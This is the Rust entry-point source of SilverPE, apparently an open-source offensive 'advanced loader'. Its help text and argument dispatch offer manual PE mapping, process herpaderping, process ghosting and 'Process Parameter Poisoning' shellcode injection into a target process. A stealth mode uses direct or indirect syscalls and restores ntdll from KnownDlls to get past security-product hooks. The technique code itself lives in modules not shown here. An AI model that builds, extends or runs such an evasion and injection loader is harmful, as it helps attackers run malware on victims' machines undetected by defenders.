mod ghosting;
mod herpaderp;
mod loader;
mod logger;
#[cfg(all(windows, target_arch = "x86_64"))]
mod parameter_poisoning;
mod pe_structures;
#[cfg(all(windows, target_arch = "x86_64"))]
mod syscalls;

use loader::{load_x64, load_x86, X64PeLoader, X86PeLoader};
use logger::{log_debug, log_error, log_info, log_ok, log_warn, set_level, LEVEL_NORMAL, LEVEL_QUIET, LEVEL_VERBOSE};
use std::collections::hash_map::RandomState;
use std::env;
use std::fs;
use std::hash::{BuildHasher, Hasher};

const BANNER: &str = r#"
  _________.__.__                   _____________________
 /   _____/|__|  |___  __ __________\______   \_   _____/
 \_____  \ |  |  |\  \/ // __ \_  __ \     ___/|    __)_ 
 /        \|  |  |_\   /\  ___/|  | \/    |    |        \
/_______  /|__|____/\_/  \___  >__|  |____|   /_______  /
        \/                   \/                       \/     
      (SilverPE - Advanced Loader)
"#;

const ALT_BANNER: &str = r#"
                       .  .    .                                        .         .                 
                   .                 .   .##++##-.       .         .   .              .             
               .                  .     *#*+*####%:            .        .                   ..       
 .                                    -##++#####%%%                   .            .       .         
                                     ##*+*#####%%%%-      .          .   .                           
                         .         =%%#*######%%%%*                           .            .         
                         . .     :%%%%%###%#%%%%%@##-         .                               .    .  
                           .    *%%%%%%%%%%%%%%%@%####*-                            .  .             
                        .      *%%%%%%%%%%@@%%%%%#######+*-    -*#%#  .      .           .           
                               %%%%%%%%%%%%@%% .#%%#%*######*.#*#%%%%.   .        .          .       
                             . *%###%%%%%%%%%.    +@#########+*##%%%.  .                             
                                #%#######%%#       .%%%######*##%%%                             .    
              :*+*.         :+#*+*##%##%%%#++**:     :%%%@%%%%%%%%%%:              .                 
.           :+####+   .:**+++++++++++**+++##########-.%%%%@%%%%%@%%%%%+           ..                 
    .      +#####+*=+*+++++++++++++++++++*###########%%%%%%%@%%@%%%%%%%##                         .   
           %######*++++++++++++++++++*########%%###%%%@%%%%%%%%%%%%%%%%@%%+    :==:                .  
          -%##%#++++++++++++++++*#########%########%#%%%%@%%%%%%%%%%%%@%%%%%%+%####%%+    .   .      
.         #%@%***********################%########%#%%%%%%%@%%=   :#@%%%%%%%@#####%%%%%  .           
         :%#####%%@@%%%###%%#################%%#%#%%%%%%%%%@%%%#:     +%%%@%####%%%%%%%*             
        :%#############%%###%%%%%######%#########%%%%%%%%%%%%@%%#+   .  :@#####%%%%%%%%+             
        %###%%%%%%%%%######%%#####%%%##%###%##*%%%%%%%%%@@@%%@%%%%*    +%%##%%%%%%%%%%#    ..        
       ####@###########%%%#####%%#####%%%#@##%%%%%%%%%%@@@%%%@%%%%%# .%@%%%@@%%@%%%%%+               
      ####%################%%%%####%%####%%@@%%%%%%%%%%@@%%%%@%%%%%%%%%%%%%%%%%@%%%%-                 
  *++%%##%#####################%%@#####%####%@@@%%%%%%%%@%%%%@%%%%%%%%#%%%%%%%%%@@%.                  
:#*#@%###%####################%%%%%@@####%%####%@@%%%%@%%%@@%%%%%%%@@#####%%%%%%@%          .        
###%*%###%#################%%%%%%%%%%%@@%###%%###%@@@%%%%%%%@%%%%%%%@%#######%%%%.         .   . .   
##@%%#%###%############%%%%%%%%%%%%%%%%%@@@####%##%%@@%%@@@%%%%%%%%%%@%#######%%                     
%%%#@#%#%###%#####%%%%%%%%%%%%%%%@@@@@@@@@@@@%#%%%#%%@@%%%%%%%%%%%%%%%%@%@@@%%:                      
%@:#@*###%%###%##%%%%%%%%%%%%%%@@@@@@@@@@@@@@@@%%%%%%%%@@%%%%%%%%%%%%%%#          .          .        
%%.*%######%%###%%%%%%%%%%%@@@@@%%%%@@@@@@@@@@@@@@%%%@%%%@%%%%%%%%%%%%%%         .           .       
## :-*#%######%###%@%%@@%%###%%%#*#%%#@@@@@@@@@@@@@@%%@@%%@@%%%%%%%%%%%%                   .         
##. :-*##%######%%####%%%%##%%%##%##%%@#@@@@@@@@@@@@@%%%@%%@@%%%%%%%%%%%                             
##*-.:+=*:+##%%%%#**##%%%#########@@%#%%@@@@@@@@@@@@@@@%%%@%%@%%%%%%%%%%                             
###%#=%%-#%%#+=#######%@%%%@%###%#%#%@%%@@@@@@@@@@@@@@@@@%%@%%@%%%%%%%%%                           . 
##%+.*@%-*@+ +##########@@%%%%###%@@%#%%@%@@@@@@@@@@@@@@@@%%%@%@%%%%%%%#.     . .              .     
####%*  =%..=##+=#######%@@%%@@@#####%%%@%@@@@@@@@@@@@@@@@@@%%@%@%%%%%@+ :@-                     .   
*#%%#= .%..-+:  .-#######%@@#%@@@@@@%#%%@%@@@@@@@@@@@@@@@@@@@%%@@@%%%%@@%@%%*             .          
###%%#**: .=.   .-*########%@%%@@%%@@%#%@%@@@@@@@@@@@@@@@@@@@@%%%@@@%@@%@@%%+     .                  
##%#%@%#. :   :**#%-=*%@@@@@#%@@@@@@@@@@@%@@@@@@@@@@@@@@@@@@@@@%%%@@@@@@@@@%                    .    
%%*#%%##:: .==.=@@@#@@@*:%@#@#####%%%@@@@@%@@@@@@@@@@@@@@@@@@@@@%%%@@@%@@#+      .          .        
#%%######.=*:  #@:%@%=@@@@*:%%#########@%@%@@@@@@@@@@@@@@@@@@@@@@%%@@@%%                        .    
**#%%###-##=-=+#*-%%-:=%%@@@@%%%%%%##%%%@%@%%@@@@@@@@@@@@@@@@@@%%%%@: .              .          .    
****#%%%%##%%%%%%%%%%%@@=-@@#-%%#######%@@@@@%%%@@@@@@@@@@@@@%%%%@*           .                      
###***%%%%@@@@%######%@@%%@@@@@#*=--##%%%@@@@@@@%%%@@@@@@@@%%%%@*.                .                  
######*%%%%######%@@##@@%+:%@@%#...:#%@*#%@@@@@@@@@%%%%%%%%%%@*        .          .                  
########%%%%@%%%%%%@%#%@@%@@+:+=...#@%-+@@%@@@@@@@@%@@%%%%@@@.                                       
###########%%%%@%%%%%#%@@%#:.=#..:##=:*@@@:=@@@@@@@@@@@%%%@@%%.    .                     .           
###############%%@%%%#%@@%%**%=:=-::=@%-%@@@#%#@%%@@@@@@@@@@%.              .                        
##################%@@%@@@@%@@-=-:-*@*::=@@+%-:-+**=-=%@@@@@+                      .               .  
################%%%%@@@@@@@%%@@@@@@@%#@@%:=@@#+=+#@@@@@@@@.                           .              
##############%%%%%%%%@@@@@@@@@@@@@@@@@@@@@@%%%%@@@@@@@@-          .                           .     
############%%%%%%%%%%%%@@@@@@@@@@@@@@@@@%@@@@@@@@@@@@*               .                             
###########%%%%%%%%%%%%%%%%%@@@@@@@@@%@@%@@@@@@@@@@@% . .     +%#=                           .
"#;

const DESCRIPTION: &str = "Author: Sh3d0w\nGitHub: https://github.com/gh5sty/SilverPE";

const HELP: &str = "Usage:
\tSilverPE.exe --x86 <FilePath>
\tSilverPE.exe --x64 <FilePath> [--stealth [--Unhook] [--Indirect]]
\tSilverPE.exe --herpaderp <FilePath> <payload.exe/.bin/.dll>
\tSilverPE.exe --ghost <FilePath> <payload.exe/.bin/.dll>
\tSilverPE.exe -p3 <FilePath> <shellcode.bin/.bin/.dll>
\tSilverPE.exe --fighter
\tSilverPE.exe --help

Options:
\t--x86         Manual-map a 32-bit PE (must run from 32-bit process)
\t--x64         Manual-map a 64-bit PE (must run from 64-bit process)
\t--herpaderp   Process herpaderping: target is overwritten on disk
\t--ghost       Process ghosting: spawn from a delete-pending section
\t--stealth     Use manual syscall path (Win10/11 x64 only; requires --x64)
\t--Unhook      Restore ntdll .text from KnownDlls before resolving SSNs
\t--Indirect    Use an `syscall; ret` gadget inside ntdll instead of in-line syscall
\t-p3           Process Parameter Poisoning: inject null-free shellcode via lpReserved
\t--fighter     Print the fighter ASCII art
\t--help        Show this help

Global:
\t--verbose     Debug level logging
\t--quiet       Errors only
\t--detach      Do not wait for the payload thread
";

const FIGHTER: &str = r#"
   \    /
_____-/\-_____                             \    /
    \_\/_/                              _____-/\-_____
                                            \_\/_/
  
                  \            /
                   \    __    /
        ____________\.-|__|-./____________
            + + ---\__| \/ |__/--- + +
                       \__/
"#;

fn random_bool() -> bool {
    let mut hasher = RandomState::new().build_hasher();
    hasher.write_u64(
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_nanos() as u64)
            .unwrap_or(0),
    );
    hasher.finish() & 1 == 0
}

fn print_banner() {
    if random_bool() {
        println!("{}", BANNER);
    } else {
        println!("{}", ALT_BANNER);
    }
}

fn main() {
    #[cfg(windows)]
    {
        use windows::Win32::System::Console::{
            GetConsoleMode, GetStdHandle, SetConsoleMode, ENABLE_VIRTUAL_TERMINAL_PROCESSING,
            STD_OUTPUT_HANDLE,
        };
        unsafe {
            if let Ok(handle) = GetStdHandle(STD_OUTPUT_HANDLE) {
                let mut mode = windows::Win32::System::Console::CONSOLE_MODE(0);
                let _ = GetConsoleMode(handle, &mut mode);
                let _ = SetConsoleMode(handle, mode | ENABLE_VIRTUAL_TERMINAL_PROCESSING);
            }
        }
    }

    let args: Vec<String> = env::args().collect();

    let level = if args.iter().any(|a| a == "--quiet") {
        LEVEL_QUIET
    } else if args.iter().any(|a| a == "--verbose") {
        LEVEL_VERBOSE
    } else {
        LEVEL_NORMAL
    };
    set_level(level);

    if level >= LEVEL_NORMAL {
        print_banner();
        println!("{}", DESCRIPTION);
    }

    let arch = if cfg!(target_pointer_width = "64") { "x64" } else { "x86" };
    log_info(&format!("The current process architecture is: {}", arch));

    if level >= LEVEL_VERBOSE {
        if let Some((major, minor, build)) = windows_version() {
            log_debug(&format!("OS version: {}.{}.{}", major, minor, build));
        }
    }

    if args.len() < 2 {
        println!("{}", HELP);
        return;
    }

    if let Err(e) = run(&args) {
        log_error(&e);
    }
}

#[cfg(all(windows, target_arch = "x86_64"))]
fn stealth_supported() -> bool {
    match windows_version() {
        Some((major, _minor, build)) => major > 10 || (major == 10 && build >= 17763),
        None => false,
    }
}

#[cfg(not(all(windows, target_arch = "x86_64")))]
fn stealth_supported() -> bool {
    false
}

#[cfg(windows)]
fn windows_version() -> Option<(u32, u32, u32)> {
    #[repr(C)]
    struct OsVersionInfoW {
        size: u32,
        major: u32,
        minor: u32,
        build: u32,
        platform: u32,
        csd: [u16; 128],
    }

    #[link(name = "ntdll")]
    unsafe extern "system" {
        fn RtlGetVersion(info: *mut OsVersionInfoW) -> i32;
    }

    let mut info = OsVersionInfoW {
        size: std::mem::size_of::<OsVersionInfoW>() as u32,
        major: 0,
        minor: 0,
        build: 0,
        platform: 0,
        csd: [0; 128],
    };

    let status = unsafe { RtlGetVersion(&mut info) };
    if status == 0 {
        Some((info.major, info.minor, info.build))
    } else {
        None
    }
}

#[cfg(not(windows))]
fn windows_version() -> Option<(u32, u32, u32)> {
    None
}

fn run(args: &[String]) -> Result<(), String> {
    let detach = args.iter().any(|a| a == "--detach");

    match args[1].as_str() {
        "--help" | "-h" | "/?" => {
            println!("{}", HELP);
            Ok(())
        }
        "--fighter" => {
            println!("{}", FIGHTER);
            Ok(())
        }
        "--x86" => {
            if args.len() < 3 {
                return Err("Missing file path for --x86".to_string());
            }
            log_info("Action => x86 loading...");
            if cfg!(target_pointer_width = "64") {
                return Err(
                    "Current process is x64, cannot load an x86 PE from a 64-bit process."
                        .to_string(),
                );
            }
            let path = &args[2];
            let bytes = read_file(path)?;
            let pe = X86PeLoader::new(bytes)?;
            if !pe.is_32bit() {
                return Err("This is not an x86 (PE32) file.".to_string());
            }
            log_ok(&format!("Image base = {:#X}", pe.optional_header.image_base));
            load_x86(&pe, detach)
        }
        "--x64" => {
            if args.len() < 3 {
                return Err("Missing file path for --x64".to_string());
            }
            log_info("Action => x64 loading...");
            if cfg!(target_pointer_width = "32") {
                return Err(
                    "Current process is x86, cannot load an x64 PE from a 32-bit process."
                        .to_string(),
                );
            }
            let stealth = args.iter().any(|a| a == "--stealth");
            let unhook = args.iter().any(|a| a == "--Unhook" || a == "--unhook");
            let indirect = args.iter().any(|a| a == "--Indirect" || a == "--indirect");
            let path = &args[2];
            let bytes = read_file(path)?;
            let pe = X64PeLoader::new(bytes)?;
            if pe.is_32bit_header() {
                return Err("This is not an x64 PE file.".to_string());
            }
            log_ok(&format!("Image base = {:#X}", pe.optional_header64.image_base));

            if stealth {
                if !stealth_supported() {
                    log_warn(
                        "Stealth requested but not supported on this OS/build; falling back to normal API",
                    );
                    return load_x64(&pe, detach);
                }

                log_ok("Stealth mode: manual syscall path enabled");
                if unhook {
                    log_ok("Ntdll unhooking enabled");
                }
                if indirect {
                    log_ok("Indirect syscall mode enabled");
                }
                #[cfg(all(windows, target_arch = "x86_64"))]
                {
                    return loader::load_x64_stealth(&pe, unhook, indirect, detach);
                }
                #[cfg(not(all(windows, target_arch = "x86_64")))]
                {
                    log_warn("Stealth path not compiled for this target; falling back");
                    return load_x64(&pe, detach);
                }
            }

            load_x64(&pe, detach)
        }
        "--herpaderp" => {
            if args.len() < 4 {
                return Err("Usage: --herpaderp <target.exe> <payload.exe>".to_string());
            }
            if args.iter().any(|a| a == "--stealth") {
                log_warn("--stealth is currently only supported for --x64; ignoring");
            }
            log_info("Action => Herpaderping...");
            herpaderp::run_herpaderp(&args[2], &args[3])
        }
        "--ghost" => {
            if args.len() < 4 {
                return Err("Usage: --ghost <target.exe> <payload.exe>".to_string());
            }
            if args.iter().any(|a| a == "--stealth") {
                log_warn("--stealth is not supported for --ghost; ignoring");
            }
            log_info("Action => Process Ghosting...");
            ghosting::run_ghost(&args[2], &args[3])
        }
        "-p3" | "--parameter-poisoning" => {
            if args.len() < 4 {
                return Err("Usage: -p3 <target.exe> <shellcode.bin>".to_string());
            }
            if args.iter().any(|a| a == "--stealth") {
                log_warn("--stealth is not supported for -p3; ignoring");
            }
            log_info("Action => Process Parameter Poisoning (P3)...");
            #[cfg(all(windows, target_arch = "x86_64"))]
            {
                parameter_poisoning::run_parameter_poisoning(&args[2], &args[3])
            }
            #[cfg(not(all(windows, target_arch = "x86_64")))]
            {
                Err("Process Parameter Poisoning requires an x64 build".to_string())
            }
        }
        other => Err(format!("Unknown command: {}\n\n{}", other, HELP)),
    }
}

fn read_file(path: &str) -> Result<Vec<u8>, String> {
    if !std::path::Path::new(path).exists() {
        return Err(format!("File not found: {}", path));
    }
    let bytes = fs::read(path).map_err(|e| format!("Failed to read file '{}': {}", path, e))?;
    log_ok(&format!("Read file successfully. Length: {}", bytes.len()));
    Ok(bytes)
}
